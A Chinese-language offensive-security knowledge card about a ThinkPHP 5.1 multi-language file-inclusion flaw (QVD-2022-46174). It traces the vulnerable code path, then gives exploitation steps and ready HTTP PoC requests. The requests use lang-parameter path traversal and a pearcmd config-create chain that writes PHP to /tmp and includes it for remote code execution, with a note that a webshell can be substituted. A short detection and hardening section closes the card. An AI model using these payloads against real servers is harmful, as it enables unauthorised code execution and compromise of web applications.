---
id: web-php-file-inclusion-thinkphp5-lang-switch-on-loadlangpack-traversal-include
title: ThinkPHP 5.1 开启 lang_switch_on 后 LoadLangPack→Lang::detect→Lang::load include：lang 参数目录穿越包含任意 PHP，配 pearcmd 写 /tmp 达成 RCE（QVD-2022-46174）
type: scenario
domain: web
path: web/php/file-inclusion
technique: thinkphp5-lang-switch-on-traversal-include
aliases:
- ThinkPHP 5.1 多语言 文件包含
- QVD-2022-46174
- lang_switch_on
- Lang::detect lang
- LoadLangPack 包含
- pearcmd /tmp getshell
- thinkphp lang rce
tags:
- php
- thinkphp
- file-inclusion
- path-traversal
- lang
- pearcmd
- rce
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:57:14+08:00'
  notes: 已对照原文与图1-8核对：App::initialize→loadLangPack→config('app.lang_switch_on')→Lang::detect（GET lang→Cookie langCookieVar→Accept-Language，strtolower 后 allowLangList 为空即接受）→setLangset→Lang::load 对 thinkPath/appPath 两组 lang 路径 is_file 后 include，与截图代码逐行一致；lang=../../../../../../www/server/php/72/lib/php/hello 包含 phpinfo、pearcmd config-create 写 /tmp/2.php 再包含均与图1-3一致。原文只写基于 thinkphp5，卡内按代码特征（App::loadLangPack/thinkPath/langDetectVar）标注 5.1；与 TP6 CVE-2022-47945 卡为不同版本路径，force 新增理由成立。未复跑环境。
---

## 一句话结论

ThinkPHP 5.1 在 `app.lang_switch_on=true` 时，`App::loadLangPack()` 会调用 `Lang::detect()` 从 GET 的 `lang`（其次 Cookie、`Accept-Language`）取值作为 `langSet`；`allowLangList` 默认为空，任意 `langSet` 都被接受并写进 `range`，随后 `Lang::load()` 把 `thinkPath.'lang'.DS.$langset.'.php'` 与 `appPath.'lang'.DS.$langset.'.php'` 交给 `include`，只做 `is_file()` 判断、没有路径过滤，`lang=../../../../../../tmp/pearcmd` 之类的穿越即可包含任意 PHP 文件；配合 `register_argc_argv=On` 用 pearcmd `config-create` 向 `/tmp/2.php` 写 PHP，再包含该文件即 RCE。

## 原理

- **入口**：`think\App::initialize()` 在路由初始化前调用 `$this->loadLangPack()`（对应文件 `thinkphp/library/think/app.php`）。
- **开关与检测**：`loadLangPack()` 先 `$this->lang->range($this->config('app.default_lang'))`；仅当 `app.lang_switch_on` 为真才执行 `$this->lang->detect()`。
- **Lang::detect() 的取值顺序**：`$langSet=''`；若 `isset($_GET[$this->langDetectVar])`（默认 `lang`）取 GET 值并 `strtolower()`；否则取 Cookie 的 `langCookieVar`；再否则从 `$_SERVER['HTTP_ACCEPT_LANGUAGE']` 正则提取语言前缀。`strtolower()` 只做小写化，不会去掉 `../`。
- **无白名单**：随后 `if (empty($this->allowLangList) || in_array($langSet, $this->allowLangList)) { $this->range = $langSet ?: $this->range; }`。默认 `allowLangList` 为空数组，条件恒真，攻击者字符串直接成为 `range`。
- **拼路径**：`loadLangPack()` 接着 `$this->request->setLangset($this->lang->range())`，然后 `$this->lang->load([$this->thinkPath.'lang'.DIRECTORY_SEPARATOR.$this->request->langset().'.php', $this->appPath.'lang'.DIRECTORY_SEPARATOR.$this->request->langset().'.php'])`。
- **sink**：`Lang::load($file,$range='')` 对每个 `$_file` 只判断 `is_file($_file)`，命中就 `$this->app->log(['LANG'].$_file); $lang = include $_file;`。`include` 会按 PHP 解析目标文件，因此只要穿越后的路径指向一个存在的 `.php` 文件（或内容含 `<?php`/`<?=` 的文件），其代码就被执行。
- **为什么能穿越**：两个候选路径都在 `lang/` 目录后拼接用户串并强制追加 `.php`，`..` 由文件系统解析；`lang=../../../../../../www/server/php/72/lib/php/hello` 最终包含 `/www/server/php/72/lib/php/hello.php`，页面直接回显其中的 `phpinfo()`。
- **升级 RCE 的 pearcmd 链**：PHP 的 `register_argc_argv=On` 时，查询串会被按 `+` 切分填入 `$argv`；把 `lang` 指向 `pearcmd.php`（如 `/tmp/pearcmd` 或发行版自带路径），查询串再传 `config-create <内容> <写入路径>`，PEAR 会把含攻击者 `<?=...?>` 的配置内容写入目标文件；随后再用同一 `lang` 穿越包含刚写入的文件，PHP 执行其中的 `<?=` 代码。
- **与 TP6 的差异**：TP6 走 `think\middleware\LoadLangPack` 中间件、配置项为 `detect_var`/`allow_lang_list`；本卡是 TP5.1 的 `App::loadLangPack` + `app.lang_switch_on` + `langDetectVar`/`allowLangList`，检测顺序与配置键均不同，不能直接照搬 TP6 的 payload 与配置判断。

## 触发条件

- 目标为 ThinkPHP 5.1 系应用，`config/app.php` 中 `lang_switch_on` 为 `true`（框架默认配置里该开关存在，需开发者开启）。
- `allowLangList` 未配置或为空（默认），或其列表可被绕过/未做严格校验。
- 服务器上存在可包含的 PHP 文件：已知路径的 phpinfo/测试文件、上传的 PHP、日志或 pearcmd.php。
- 走 pearcmd 链时还需 `register_argc_argv=On`，且 `pearcmd.php` 存在、写入目录（如 `/tmp`）可写。

## 利用步骤

1. 探测开关与穿越：请求 `GET /index?lang=../../../../../../<已知php文件相对路径去掉.php>`，观察响应是否执行该文件的 PHP 内容或回显其输出。
2. 若 GET 被拦截，改用 `Cookie: lang=<payload>`；`Accept-Language` 也能进入同一检测分支。
3. 直接包含已有 PHP：把目标文件放到 PHP 进程可读路径，`lang` 用足够的 `../` 从 `thinkphp/lang/` 或 `application/lang/` 逃出后指向它。
4. pearcmd 写文件：让 `lang` 指向 `pearcmd`，查询串以 `+config-create+` 开头传入内容和写入路径，例如
   `GET /index?lang=../../../../../../tmp/pearcmd&+config-create+/<?=phpinfo()?>+/tmp/2.php`
   响应中应出现 `PEAR_Config` 文本，说明 `/tmp/2.php` 已写入。
5. 再请求 `GET /index?lang=../../../../../../tmp/2` 包含刚写入的文件，确认 PHP 执行；把内容换成 webshell 即可交互。

## PoC

```http
GET /index?lang=../../../../../../www/server/php/72/lib/php/hello HTTP/1.1
Host: target
```

```text
# 拼接后的路径（框架 thinkPath + lang + langset + .php）
/thinkphp/lang/../../../../../../www/server/php/72/lib/php/hello.php
# 响应回显该文件的 phpinfo()
```

```http
GET /index?lang=../../../../../../tmp/pearcmd&+config-create+/<?=phpinfo()?>+/tmp/2.php HTTP/1.1
Host: target
```

```http
GET /index?lang=../../../../../../tmp/2 HTTP/1.1
Host: target
```

```text
# 第一请求响应返回 PEAR_Config 配置文本，/tmp/2.php 写入成功
# 第二请求的响应中出现 phpinfo 页面
```

## 变体与关联

- 变体：直接包含上传文件/日志/会话文件时，注意 `lang` 拼接后强制补 `.php`，目标需是 `.php` 结尾或本身含 PHP 标签。
- 变体：没有 pearcmd 时，用 `php://filter` 做源码读取（`pathinfo` 对 wrapper 的处理随版本而变，需实测），或包含日志中的 PHP 片段。
- 关联：[[web-php-file-inclusion-thinkphp6-loadlangpack-detect-var-traversal-include]] 是同框架 TP6 ≤6.0.13 的中间件版本；本卡是 TP5.1 的 `lang_switch_on`/`loadLangPack` 路径，配置开关、检测顺序与候选路径不同；[[web-php-file-inclusion-pearcmd-argv-config-create-webshell]] 是 pearcmd 写入的通用手法。
- 边界：`lang_switch_on=false`、`allowLangList` 严格白名单、`lang` 被前置 WAF 拦截、无任何可包含 PHP 文件、或 `register_argc_argv=Off` 且无其它写文件原语时链不成立。

## 检测与防御

- 检测：请求的 `lang`（GET/Cookie/Accept-Language）出现 `../`、绝对路径、`pearcmd`、`php://`；响应出现 PEAR_Config 文本或异常 phpinfo；`thinkphp/lang`、`application/lang` 之外的文件被 include；随后出现新增 `.php` 文件。
- 修复：关闭 `lang_switch_on`（不需要多语言时）；升级到修复版本；对 `lang` 做 `[a-z0-9_-]` 白名单并配置 `allowLangList`。
- 加固：`Lang::load` 前用 `realpath()` 限定在语言目录；`register_argc_argv=Off`；移除 pearcmd/PEAR；上传目录禁止脚本解析；`open_basedir` 限制语言目录。
